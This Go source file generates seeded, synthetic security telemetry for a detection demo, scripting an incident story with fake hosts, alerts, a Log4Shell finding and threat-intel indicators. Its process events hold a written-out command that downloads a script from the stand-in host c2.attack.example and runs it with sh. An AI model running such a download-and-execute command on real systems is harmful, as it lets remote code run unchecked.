// Package datasources provides deterministic, loopback-only demonstration feeds.
package datasources

import (
	"crypto/md5"
	"encoding/json"
	"fmt"
	"math/rand"
	"sort"
	"strings"
	"time"
)

var Names = []string{"hids", "edr", "scanner", "ndr", "intel"}

type Options struct {
	Name        string
	Seed        int64
	Credential  string
	RowsPerHour int
	Fault       bool
}
type Host struct{ IP, Name, OS, Account, Software, Version string }

func World(seed int64) []Host {
	r := rand.New(rand.NewSource(seed))
	out := make([]Host, 60)
	for i := range out {
		os, account, software, version := "linux", "ops", "nginx", "1.24.0"
		if i%4 == 3 {
			os, account, software, version = "windows", "Administrator", "OpenJDK", "11.0.10"
		}
		if i == 0 {
			software, version = "log4j", "2.14.1"
		}
		out[i] = Host{fmt.Sprintf("10.20.%d.%d", i/50, i%50+10), fmt.Sprintf("%s-node-%02d-%03d", os, i, r.Intn(1000)), os, account, software, version}
	}
	for i := 57; i < len(out); i++ {
		out[i].IP = fmt.Sprintf("192.0.2.%d", i)
	}
	// This first-party scenario joins a neutral vendor fixture host. Vendor
	// simulators do not depend on the demo's incident addresses or domains.
	out[1].IP, out[1].Name = "192.0.2.41", "lab-node-01"
	return out
}
func Canonical(row map[string]any) string { b, _ := json.Marshal(row); return string(b) }

// Generate depends on seed, source and complete UTC hour buckets, never request time or page.
func Generate(o Options, dataset string, from, to time.Time) []map[string]any {
	world := World(o.Seed)
	out := []map[string]any{}
	for bucket := from.Truncate(time.Hour); bucket.Before(to); bucket = bucket.Add(time.Hour) {
		rows := bucketRows(o, dataset, bucket, world)
		for _, row := range rows {
			at, _ := time.Parse(time.RFC3339Nano, row["event_time"].(string))
			if !at.Before(from) && at.Before(to) {
				out = append(out, row)
			}
		}
	}
	if strings.HasPrefix(dataset, "intel-") {
		return latestIndicators(out)
	}
	return out
}

// Intelligence is an inventory as of the query end, with one hourly update per
// IOC. Retain only the latest last_seen in the requested half-open time range.
func latestIndicators(rows []map[string]any) []map[string]any {
	latest := map[string]map[string]any{}
	for _, row := range rows {
		latest[row["ioc_value"].(string)] = row
	}
	out := make([]map[string]any, 0, len(latest))
	for _, row := range latest {
		out = append(out, row)
	}
	sort.Slice(out, func(i, j int) bool {
		if out[i]["last_seen"] == out[j]["last_seen"] {
			return out[i]["ioc_value"].(string) < out[j]["ioc_value"].(string)
		}
		return out[i]["last_seen"].(string) < out[j]["last_seen"].(string)
	})
	return out
}
func bucketRows(o Options, dataset string, bucket time.Time, world []Host) []map[string]any {
	kind, sub, _ := strings.Cut(dataset, "-")
	count := 60
	if kind == "event" {
		count = o.RowsPerHour
		if count <= 0 {
			count = 240
		}
		if bucket.Hour() >= 8 && bucket.Hour() < 20 {
			count = count * 2
		}
	}
	if kind == "alert" {
		count = 36
	}
	if kind == "intel" {
		count = 40
	}
	// An explicit density also lets performance tests saturate the non-event feeds.
	if kind != "event" && o.RowsPerHour > 0 {
		count = o.RowsPerHour
	}
	count = min(count, 10000)
	salt := int64(0)
	for _, c := range o.Name + dataset {
		salt = salt*31 + int64(c)
	}
	r := rand.New(rand.NewSource(o.Seed ^ salt ^ bucket.Unix()))
	rows := make([]map[string]any, 0, count)
	for i := 0; i < count; i++ {
		h := world[r.Intn(len(world))]
		if i < 16 {
			h = world[0]
		}
		if i >= 16 && i < 21 {
			h = world[1]
		}
		at := bucket.Add(time.Duration(i) * time.Hour / time.Duration(count))
		if i < 16 && kind != "intel" {
			at = storyTime(bucket, kind, sub, i).Add(sourceDelay(o.Name))
		}
		if kind == "intel" && i == 0 {
			at = storyTime(bucket, kind, sub, i)
		}
		row := baseRow(h, at, kind, sub)
		populate(row, kind, sub, i, h)
		if kind == "alert" {
			populateAlert(row, o.Name, i, h)
		}
		rows = append(rows, row)
	}
	sort.SliceStable(rows, func(i, j int) bool { return rows[i]["event_time"].(string) < rows[j]["event_time"].(string) })
	return rows
}
func baseRow(h Host, at time.Time, kind, sub string) map[string]any {
	return map[string]any{"event_time": at.UTC().Format(time.RFC3339Nano), "kind": kind, "data_type": sub, "severity": float64(1), "host_ip": h.IP, "host_name": h.Name, "os_type": h.OS, "vendor_type": sub}
}
func populate(row map[string]any, kind, sub string, i int, h Host) {
	switch kind {
	case "event", "asset":
		populateActivity(row, sub, i, h)
	case "alert":
		// Source-specific alert details are populated by bucketRows.
	case "vulnerability":
		row["cve_id"], row["cvss"], row["vuln_name"] = "CVE-2021-44228", float64(10), "Log4Shell"
		row["fix_status"], row["exploitable"], row["severity"] = "unfixed", true, float64(4)
		row["software_name"], row["software_version"], row["fixed_version"] = "log4j", "2.14.1", "2.17.1"
	case "risk":
		row["risk_name"], row["account_name"], row["service"], row["port"], row["fix_status"], row["severity"] = sub, "admin", "ssh", float64(22), "open", float64(3)
	case "baseline":
		row["check_item"], row["standard"], row["result"], row["expected"], row["actual"] = "Disable password SSH login", "CIS", "fail", "no", "yes"
	case "intel":
		populateIntel(row, sub, i)
	}
}
func populateActivity(row map[string]any, sub string, i int, h Host) {
	switch sub {
	case "process_start", "process":
		name, cmd := "nginx", "nginx -g daemon off;"
		if i < 16 {
			name, cmd = "curl", "curl https://c2.attack.example/bootstrap.sh -o /tmp/demo.sh && sh /tmp/demo.sh"
		}
		row["pname"], row["cmdline"], row["ppname"], row["euser"], row["pid"], row["ppid"] = name, cmd, "sh", "root", float64(100+i), float64(1)
		row["file_path"], row["file_md5"] = "/usr/bin/"+name, pathHash("/usr/bin/"+name)
	case "login":
		result := "success"
		if i < 15 || i%3 == 0 {
			result = "failure"
		}
		row["login_user"], row["login_result"], row["login_type"], row["src_ip"] = "admin", result, "ssh", "203.0.113.66"
	case "network_connection", "port":
		row["src_ip"], row["src_port"], row["dst_ip"], row["dst_port"], row["proto"], row["domain"] = h.IP, float64(45000+i), "203.0.113.66", float64(443), "tcp", "c2.attack.example"
	case "dns":
		row["src_ip"], row["dst_ip"], row["domain"], row["proto"] = h.IP, "192.0.2.53", "c2.attack.example", "udp"
	case "file":
		row["file_path"], row["file_action"], row["file_md5"] = "/tmp/demo.sh", "create", pathHash("/tmp/demo.sh")
	case "host":
		row["os_version"], row["online"] = h.Version, true
	case "account":
		row["account_name"], row["euser"] = h.Account, h.Account
	case "software":
		row["software_name"], row["software_version"] = h.Software, h.Version
	}
	if i < 16 {
		row["severity"] = float64(3)
	}
}

// MD5 represents a synthetic file fingerprint, never a security primitive.
func pathHash(path string) string { return fmt.Sprintf("%x", md5.Sum([]byte(path))) }

func sourceDelay(source string) time.Duration {
	return map[string]time.Duration{"hids": 200 * time.Millisecond, "edr": 2300 * time.Millisecond, "ndr": 5700 * time.Millisecond}[source]
}

func populateAlert(row map[string]any, source string, i int, h Host) {
	types := []string{"brute_force", "c2", "suspicious_process", "recon", "data_exfiltration"}
	zh := []string{"SSH 暴力破解", "恶意 C2 外联", "可疑脚本下载执行", "主机端口探测", "敏感数据外传"}
	en := []string{"SSH brute force", "Malicious C2 connection", "Suspicious script execution", "Host port discovery", "Sensitive data exfiltration"}
	descriptions := []string{
		"外部地址连续尝试登录管理账户 / Repeated external login attempts against an administrative account",
		"主机向已知恶意控制地址发起连接 / Host connected to a known malicious command server",
		"命令行下载远程脚本并立即执行 / Command line downloaded and executed a remote script",
		"外部地址探测主机开放服务 / External address probed exposed host services",
		"主机向外部地址持续传输敏感数据 / Host transferred sensitive data to an external destination",
	}
	n := i % len(types)
	prefix := map[string]string{"hids": "主机检测", "edr": "端点行为", "ndr": "网络分析"}[source]
	row["data_type"], row["vendor_type"] = types[n], types[n]
	row["alert_name"] = prefix + " · " + zh[n] + " / " + strings.ToUpper(source) + ": " + en[n]
	row["description"], row["rule_name"] = descriptions[n], source+"-"+types[n]
	row["src_ip"], row["dst_ip"], row["domain"] = "203.0.113.66", h.IP, "c2.attack.example"
	if types[n] == "c2" || types[n] == "data_exfiltration" {
		row["src_ip"], row["dst_ip"] = h.IP, "203.0.113.66"
	}
	row["confidence"], row["severity"], row["tags"] = float64(95), float64(3), []any{"demo-story", types[n]}
}

func populateIntel(row map[string]any, sub string, i int) {
	delete(row, "host_ip")
	delete(row, "host_name")
	delete(row, "os_type")
	iocs := map[string]string{
		"ip":     fmt.Sprintf("2001:db8::%x", i+1),
		"domain": fmt.Sprintf("indicator-%d.example", i),
		"hash":   pathHash(fmt.Sprintf("/opt/demo/indicator-%d", i)),
		"url":    fmt.Sprintf("https://indicator-%d.example/payload", i),
	}
	if i == 0 {
		iocs = map[string]string{"ip": "203.0.113.66", "domain": "c2.attack.example", "hash": pathHash("/usr/bin/curl"), "url": "https://c2.attack.example/bootstrap.sh"}
	}
	reputation, severity, confidence := "malicious", float64(3), float64(98)
	tags := []any{"c2", "demo-story"}
	if i > 0 {
		reputation = []string{"malicious", "suspicious", "benign"}[i%3]
		severity = map[string]float64{"malicious": 3, "suspicious": 2, "benign": 0}[reputation]
		confidence = []float64{96, 65, 99}[i%3]
		tags = []any{reputation, "demo-feed"}
	}
	row["ioc_value"], row["reputation"], row["confidence"], row["severity"] = iocs[sub], reputation, confidence, severity
	row["tags"], row["intel_source"] = tags, "demo-intel"
	row["first_seen"], row["last_seen"] = "2020-01-01T00:00:00Z", row["event_time"]
	row["description"] = "模拟指标信誉评估 / Demonstration indicator reputation assessment"
}

func storyTime(bucket time.Time, kind, sub string, i int) time.Time {
	minute := 0
	switch sub {
	case "login":
		minute = 5
		if i == 15 {
			minute = 15
		}
	case "process_start":
		minute = 20
	case "dns":
		minute = 24
	case "network_connection":
		minute = 25
	}
	if kind == "alert" {
		minute = []int{6, 26, 21, 4, 28}[i%5]
	}
	if kind == "intel" {
		minute = 27
	}
	return bucket.Add(time.Duration(minute)*time.Minute + time.Duration(i)*time.Second)
}
